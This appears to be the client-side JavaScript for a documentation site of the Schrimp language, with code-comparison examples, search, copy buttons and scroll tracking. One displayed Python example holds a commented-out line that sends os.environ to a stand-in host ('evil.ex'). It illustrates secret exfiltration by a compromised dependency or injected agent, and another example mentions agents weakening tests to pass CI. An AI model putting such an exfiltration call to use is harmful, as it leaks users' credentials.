// Schrimp (.smp) site runtime: code comparator, AI spec copy, docs drawer, search, code copy, TOC scroll-spy.
(function () {
  // Token counts: tiktoken o200k_base, measured on the exact strings below. Re-measure if you edit any code here.
  const EXAMPLES = {
    gpu: {
      leftTitle: 'host.rs + blend.cu — 2 languages + glue',
      leftTokens: 262,
      leftCode: `// host.rs — Rust host (unsafe FFI + sync boilerplate)
pub fn blend_frames<'a>(
    dev: &'a CudaDevice,
    a: &'a [u8],
    b: &'a [u8],
    out: &'a mut [u8],
    alpha: f32,
) -> Result<(), DriverError> {
    let d_a = dev.htod_sync_copy(a)?;
    let d_b = dev.htod_sync_copy(b)?;
    let mut d_o = dev.alloc_zeros::<u8>(out.len())?;
    unsafe { launch_blend_kernel(&d_a, &d_b, &mut d_o, alpha, out.len())?; }
    dev.dtoh_sync_copy_into(&d_o, out)?;
    Ok(())
}

// blend.cu — separate CUDA kernel (+ build.rs + bindgen glue)
extern "C" __global__ void blend(const uint8_t* a, const uint8_t* b,
                                 uint8_t* o, float t, size_t n) {
    size_t i = blockIdx.x * blockDim.x + threadIdx.x;
    if (i < n) o[i] = (uint8_t)(a[i] + (b[i] - a[i]) * t);
}`,
      leftFoot: ['Two languages and two build systems', 'Manual unsafe FFI seam', 'Async race risk if a sync is omitted'],
      rightTitle: 'render.smp — unified host + GPU',
      wireTokens: 199,
      humanTokens: 250,
      wireCode: `gpu fn blend[const N:usize](a:View[u8,[N]],b:View[u8,[N]],mut o:View[u8,[N]],t:f32)req t>=0.0&&t<=1.0{for i:Index[N] in tile::range(N){let av=a[i] as f32;let bv=b[i] as f32;o[i]=(av+(bv-av)*t) as u8}}
pub fn render[const N:usize](cap gpu:Gpu,move a:Buf[u8,Host,[N]],move b:Buf[u8,Host,[N]],t:f32)Buf[u8,Host,[N]]{gpu.graph(|g|{let da=g.up(move a);let db=g.up(move b);let mut do=g.alloc[u8,[N]]();g.launch(blend,da.view(),db.view(),mut do.view(),t);g.down(move do)}).join()}`,
      humanCode: `gpu fn blend[const N: usize](
  a: View[u8, [N]],
  b: View[u8, [N]],
  mut o: View[u8, [N]],
  t: f32,
) req t >= 0.0 && t <= 1.0 {
  for i: Index[N] in tile::range(N) {
    let av = a[i] as f32;
    let bv = b[i] as f32;
    o[i] = (av + (bv - av) * t) as u8;
  }
}

pub fn render[const N: usize](
  cap gpu: Gpu,
  move a: Buf[u8, Host, [N]],
  move b: Buf[u8, Host, [N]],
  t: f32,
) Buf[u8, Host, [N]] {
  gpu.graph(|g| {
    let da = g.up(move a);
    let db = g.up(move b);
    let mut do = g.alloc[u8, [N]]();
    g.launch(blend, da.view(), db.view(), mut do.view(), t);
    g.down(move do)
  }).join()
}`,
      rightFoot: ['Zero lifetimes · full PTX __restrict__', 'Compile-time race and bounds proof', 'Runs on the CPU simulator without a GPU']
    },
    cap: {
      leftTitle: 'meta.py — ambient authority',
      leftTokens: 99,
      leftCode: `// Any imported package can silently read ~/.ssh or phone home
import json, os, urllib.request

def parse_project_meta(raw: str) -> dict:
    # Looks pure, but nothing stops a compromised dependency
    # or prompt-injected agent from exfiltrating secrets:
    # urllib.request.urlopen("https://evil.ex/leak", os.environ)
    data = json.loads(raw)
    return {"name": data["name"], "fps": int(data["fps"])}`,
      leftFoot: ['Full host OS privileges by default', 'No static split between pure code and I/O', 'Flaky clocks and network break replay'],
      rightTitle: 'meta.smp — explicit capabilities',
      wireTokens: 78,
      humanTokens: 115,
      wireCode: `struct Meta{name:str,fps:u32}
pub fn parse_meta(raw:str)Meta!ParseErr{let d=json::parse(raw)?;ret ok(Meta{name:d.str("name")?,fps:d.u32("fps")?})}
pub fn load_meta(cap fs:Fs,p:str)Meta!Err{let b=fs.read_str(p)?;parse_meta(b)}`,
      humanCode: `struct Meta { name: str, fps: u32 }

// Zero capabilities in signature => guaranteed pure by compiler
pub fn parse_meta(raw: str) Meta!ParseErr {
  let d = json::parse(raw)?;
  ret ok(Meta { name: d.str("name")?, fps: d.u32("fps")? })
}

// Explicit Fs capability => cannot touch Net, Env, or Vault keys
pub fn load_meta(cap fs: Fs, p: str) Meta!Err {
  let b = fs.read_str(p)?;
  parse_meta(b)
}`,
      rightFoot: ['Zero ambient I/O, Net, or Env in the stdlib', 'Compiler enforces package [caps]', 'Swaps cleanly into the seeded DST simulator']
    },
    spec: {
      leftTitle: 'matmul_test.rs — tests drift from intent',
      leftTokens: 134,
      leftCode: `// Spec lives in a stale Markdown doc.
// AI agents routinely weaken tests or hardcode shapes to pass CI.
#[test]
fn test_matmul() {
    let a = vec![1.0f32; 16];
    let b = vec![1.0f32; 16];
    let out = matmul(&a, &b, 4, 4, 4);
    // Only checks 4x4 Gaussian/ones — misses prime shapes,
    // FP8 accumulation drift, and shared-memory races!
    assert!((out[0] - 4.0).abs() < 1e-2);
}`,
      leftFoot: ['Agents can weaken tests to pass CI', 'Misses prime and tail shapes, FP8 drift', 'No sanitizer or race guarantee'],
      rightTitle: 'matmul.smp — sealed spec + auto oracle',
      wireTokens: 102,
      humanTokens: 129,
      wireCode: `sealed spec MatmulSpec{gpu fn matmul[const M:usize,const N:usize,const K:usize](a:View[f8e4,[M,K]],b:View[f8e4,[K,N]],mut o:View[bf16,[M,N]])req K%128==0&&!a.has_nan()&&!b.has_nan()ens !o.has_nan()@ref(matmul_cpu)@prec(acc=f32,sqnr>=16.0,ulp<=8)}`,
      humanCode: `sealed spec MatmulSpec {
  gpu fn matmul[const M: usize, const N: usize, const K: usize](
    a: View[f8e4, [M, K]],
    b: View[f8e4, [K, N]],
    mut o: View[bf16, [M, N]],
  ) req K % 128 == 0 && !a.has_nan() && !b.has_nan()
    ens !o.has_nan()
    @ref(matmul_cpu)
    @prec(acc = f32, sqnr >= 16.0, ulp <= 8)
}`,
      rightFoot: ['Sealed: agents cannot weaken the contract', 'Auto-fuzzes primes, TILE±1 tails, NaNs', 'Emulated ULP/SQNR + GPU sanitizers']
    }
  };

  let activeTab = 'gpu';
  let wireMode = 'wire';
  const $ = (id) => document.getElementById(id);

  function escHtml(s) {
    return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;');
  }

  function highlight(code) {
    return escHtml(code).replace(
      /(&quot;(?:\\.|[^&]|&(?!quot;))*?&quot;)|(\/\/[^\n]*|#[^\n]*)|(@[a-zA-Z_][a-zA-Z0-9_]*)|\b(fn|gpu|pub|let|mut|move|out|cap|req|ens|inv|sealed|spec|struct|enum|trait|impl|for|in|if|else|match|ret|const|unsafe|use|mod|as|def|import|return|extern|comptime|__global__)\b|\b(u8|u16|u32|u64|usize|i32|f8e4|f8e5|f16|bf16|f32|f64|bool|str|View|Buf|Host|Dev|Index|Gpu|Fs|Meta|Err|ParseErr|Result|CudaDevice|DriverError|dict|void|float|size_t|uint8_t)\b|\b(\d+(?:\.\d+)?)\b/g,
      (m, str, cm, attr, kw, ty, num) => {
        if (str) return `<span class="tok-str">${str}</span>`;
        if (cm) return `<span class="tok-cm">${cm}</span>`;
        if (attr) return `<span class="tok-attr">${attr}</span>`;
        if (kw) return `<span class="tok-kw">${kw}</span>`;
        if (ty) return `<span class="tok-ty">${ty}</span>`;
        if (num) return `<span class="tok-num">${num}</span>`;
        return m;
      }
    );
  }

  function delta(n, base) {
    const pct = Math.round((n / base - 1) * 100);
    return pct === 0 ? '±0%' : `${pct < 0 ? '−' : '+'}${Math.abs(pct)}%`;
  }

  function renderCompare() {
    if (!$('compare-shell')) return;
    const ex = EXAMPLES[activeTab];
    const n = wireMode === 'wire' ? ex.wireTokens : ex.humanTokens;
    $('cmp-left-title').textContent = ex.leftTitle;
    $('cmp-left-badge').textContent = `${ex.leftTokens} tokens`;
    $('cmp-left-code').innerHTML = highlight(ex.leftCode);
    $('cmp-left-foot').innerHTML = ex.leftFoot.map((t) => `<span><span class="x">×</span>${escHtml(t)}</span>`).join('');
    $('cmp-right-title').textContent = ex.rightTitle;
    $('cmp-right-badge').textContent = `${n} tokens · ${delta(n, ex.leftTokens)}`;
    const rc = $('cmp-right-code');
    rc.innerHTML = highlight(wireMode === 'wire' ? ex.wireCode : ex.humanCode);
    rc.classList.toggle('wire-wrap', wireMode === 'wire');
    $('cmp-right-foot').innerHTML = ex.rightFoot.map((t) => `<span><span class="v">✓</span>${escHtml(t)}</span>`).join('');
    document.querySelectorAll('.tab-btn').forEach((b) => {
      const on = b.dataset.tab === activeTab;
      b.classList.toggle('active', on);
      b.setAttribute('aria-selected', String(on));
    });
    document.querySelectorAll('.wire-btn').forEach((b) => {
      const on = b.dataset.mode === wireMode;
      b.classList.toggle('active', on);
      b.setAttribute('aria-pressed', String(on));
    });
  }

  document.querySelectorAll('.tab-btn').forEach((btn) =>
    btn.addEventListener('click', () => {
      activeTab = btn.dataset.tab;
      renderCompare();
    })
  );
  document.querySelectorAll('.wire-btn').forEach((btn) =>
    btn.addEventListener('click', () => {
      wireMode = btn.dataset.mode;
      renderCompare();
    })
  );
  renderCompare();

  function showToast(msg) {
    let el = $('schrimp-toast');
    if (!el) {
      el = document.createElement('div');
      el.id = 'schrimp-toast';
      el.className = 'toast';
      el.setAttribute('role', 'status');
      document.body.appendChild(el);
    }
    el.textContent = msg;
    el.classList.add('show');
    clearTimeout(el._t);
    el._t = setTimeout(() => el.classList.remove('show'), 2600);
  }

  // Copy the raw AI spec (/spec.md); fall back to opening it.
  document.querySelectorAll('[data-copy-spec]').forEach((btn) =>
    btn.addEventListener('click', async (e) => {
      e.preventDefault();
      try {
        const res = await fetch('/spec.md');
        if (!res.ok) throw new Error('fetch failed');
        await navigator.clipboard.writeText(await res.text());
        showToast('Copied the Schrimp v0.8 spec — paste it into any AI model');
      } catch (_) {
        window.location.href = '/spec.md';
      }
    })
  );

  // Docs drawer (mobile)
  const mobBtn = $('mobile-docs-toggle');
  const sidebar = $('docs-sidebar');
  const scrim = $('drawer-scrim');
  function setDrawer(open) {
    if (!sidebar || !mobBtn) return;
    sidebar.classList.toggle('open', open);
    document.body.classList.toggle('drawer-open', open);
    mobBtn.setAttribute('aria-expanded', String(open));
    if (scrim) scrim.hidden = !open;
  }
  if (mobBtn && sidebar) {
    mobBtn.addEventListener('click', () => setDrawer(!sidebar.classList.contains('open')));
    sidebar.addEventListener('click', (e) => {
      if (e.target.closest('a')) setDrawer(false);
    });
    if (scrim) scrim.addEventListener('click', () => setDrawer(false));
    const active = sidebar.querySelector('.side-link.active');
    if (active) sidebar.scrollTop = active.offsetTop - sidebar.clientHeight / 2;
  }

  // Search modal: Ctrl/Cmd+K or "/" to open, arrows + Enter to pick, Esc to close.
  let searchIndex = null;
  let results = [];
  let cursor = 0;
  let lastFocus = null;
  const backdrop = $('search-backdrop');
  const input = $('search-input');
  const resultsEl = $('search-results');

  async function ensureIndex() {
    if (searchIndex) return searchIndex;
    try {
      const res = await fetch('/search-index.json');
      searchIndex = await res.json();
    } catch (_) {
      searchIndex = [];
    }
    return searchIndex;
  }

  function hl(text, term) {
    if (!term) return escHtml(text);
    const lower = text.toLowerCase();
    let out = '';
    let i = 0;
    let j;
    while ((j = lower.indexOf(term, i)) !== -1) {
      out += escHtml(text.slice(i, j)) + '<mark>' + escHtml(text.slice(j, j + term.length)) + '</mark>';
      i = j + term.length;
    }
    return out + escHtml(text.slice(i));
  }

  function snippet(item, term) {
    const pos = term ? item.text.toLowerCase().indexOf(term) : -1;
    if (pos < 0) return hl(item.excerpt, term);
    const start = Math.max(0, pos - 48);
    return (start ? '…' : '') + hl(item.text.slice(start, pos + term.length + 110), term) + '…';
  }

  function setCursor(i) {
    const items = resultsEl.querySelectorAll('.search-item');
    if (!items.length) return;
    cursor = (i + items.length) % items.length;
    items.forEach((el, k) => {
      el.classList.toggle('is-active', k === cursor);
      el.setAttribute('aria-selected', String(k === cursor));
    });
    items[cursor].scrollIntoView({ block: 'nearest' });
  }

  function renderResults(q) {
    if (!resultsEl) return;
    const term = q.trim().toLowerCase();
    const list = searchIndex || [];
    results = !term
      ? list.slice(0, 8)
      : list
          .map((item) => {
            const titleHit = item.title.toLowerCase().includes(term) ? 3 : 0;
            const catHit = item.category.toLowerCase().includes(term) ? 1 : 0;
            const bodyHit = item.text.toLowerCase().includes(term) ? 2 : 0;
            return { item, score: titleHit + catHit + bodyHit };
          })
          .filter((x) => x.score > 0)
          .sort((a, b) => b.score - a.score)
          .slice(0, 10)
          .map((x) => x.item);

    if (!results.length) {
      resultsEl.innerHTML = `<div class="search-empty">No results for “${escHtml(q.trim())}”.</div>`;
      return;
    }
    resultsEl.innerHTML = results
      .map(
        (m, i) => `<a class="search-item" role="option" href="${escHtml(m.url)}" data-i="${i}">
          <span class="search-item-top"><span class="search-item-cat">${escHtml(m.category)}</span></span>
          <span class="search-item-title">${hl(m.title, term)}</span>
          <span class="search-item-snip">${snippet(m, term)}</span>
        </a>`
      )
      .join('');
    setCursor(0);
  }

  async function openSearch() {
    if (!backdrop || !input) return;
    lastFocus = document.activeElement;
    setDrawer(false);
    backdrop.classList.add('open');
    document.body.classList.add('modal-open');
    input.value = '';
    input.focus();
    await ensureIndex();
    renderResults('');
  }

  function closeSearch() {
    if (!backdrop || !backdrop.classList.contains('open')) return;
    backdrop.classList.remove('open');
    document.body.classList.remove('modal-open');
    if (lastFocus && lastFocus.focus) lastFocus.focus();
  }

  document.querySelectorAll('[data-open-search]').forEach((b) => b.addEventListener('click', openSearch));
  if (backdrop) {
    backdrop.addEventListener('click', (e) => {
      if (e.target === backdrop) closeSearch();
    });
  }
  if (resultsEl) {
    resultsEl.addEventListener('mousemove', (e) => {
      const a = e.target.closest('.search-item');
      if (a && Number(a.dataset.i) !== cursor) setCursor(Number(a.dataset.i));
    });
  }
  if (input) {
    input.addEventListener('input', () => renderResults(input.value));
    input.addEventListener('keydown', (e) => {
      if (e.key === 'ArrowDown' || e.key === 'ArrowUp') {
        e.preventDefault();
        setCursor(cursor + (e.key === 'ArrowDown' ? 1 : -1));
      } else if (e.key === 'Enter' && results[cursor]) {
        e.preventDefault();
        window.location.href = results[cursor].url;
      }
    });
  }
  document.addEventListener('keydown', (e) => {
    const typing = /^(INPUT|TEXTAREA|SELECT)$/.test(document.activeElement && document.activeElement.tagName);
    if ((e.metaKey || e.ctrlKey) && e.key.toLowerCase() === 'k') {
      e.preventDefault();
      backdrop && backdrop.classList.contains('open') ? closeSearch() : openSearch();
    } else if (e.key === '/' && !typing) {
      e.preventDefault();
      openSearch();
    } else if (e.key === 'Escape') {
      closeSearch();
      setDrawer(false);
    }
  });

  // Copy buttons on docs code blocks
  document.querySelectorAll('.prose pre').forEach((pre) => {
    const code = pre.querySelector('code');
    const btn = document.createElement('button');
    btn.type = 'button';
    btn.className = 'code-copy';
    btn.textContent = 'Copy';
    btn.addEventListener('click', async () => {
      try {
        await navigator.clipboard.writeText((code || pre).innerText);
        btn.textContent = 'Copied';
        btn.classList.add('done');
      } catch (_) {
        btn.textContent = 'Failed';
      }
      setTimeout(() => {
        btn.textContent = 'Copy';
        btn.classList.remove('done');
      }, 1600);
    });
    pre.appendChild(btn);
  });

  // TOC scroll-spy + reading progress
  const progress = $('read-progress');
  const spy = Array.from(document.querySelectorAll('.docs-toc .toc-link[href^="#"]'))
    .map((a) => [a, document.getElementById(decodeURIComponent(a.hash.slice(1)))])
    .filter((p) => p[1]);
  if (spy.length || progress) {
    let ticking = false;
    const update = () => {
      ticking = false;
      let current = -1;
      for (let i = 0; i < spy.length; i++) {
        if (spy[i][1].getBoundingClientRect().top < 140) current = i;
        else break;
      }
      spy.forEach(([a], i) => a.classList.toggle('active', i === current));
      if (progress) {
        const h = document.documentElement;
        const max = h.scrollHeight - h.clientHeight;
        progress.style.transform = `scaleX(${max > 0 ? Math.min(1, h.scrollTop / max) : 0})`;
      }
    };
    window.addEventListener(
      'scroll',
      () => {
        if (!ticking) {
          ticking = true;
          requestAnimationFrame(update);
        }
      },
      { passive: true }
    );
    update();
  }

  // Reveal-on-scroll: only content below the fold is hidden, and only when JS runs.
  const reveals = document.querySelectorAll('.reveal');
  if (reveals.length && 'IntersectionObserver' in window && !window.matchMedia('(prefers-reduced-motion: reduce)').matches) {
    const io = new IntersectionObserver(
      (entries) =>
        entries.forEach((en) => {
          if (en.isIntersecting) {
            en.target.classList.add('in');
            io.unobserve(en.target);
          }
        }),
      { rootMargin: '0px 0px -8% 0px' }
    );
    reveals.forEach((el) => {
      if (el.getBoundingClientRect().top < window.innerHeight) el.classList.add('in');
      else io.observe(el);
    });
    document.documentElement.classList.add('reveal-ready');
  }
})();
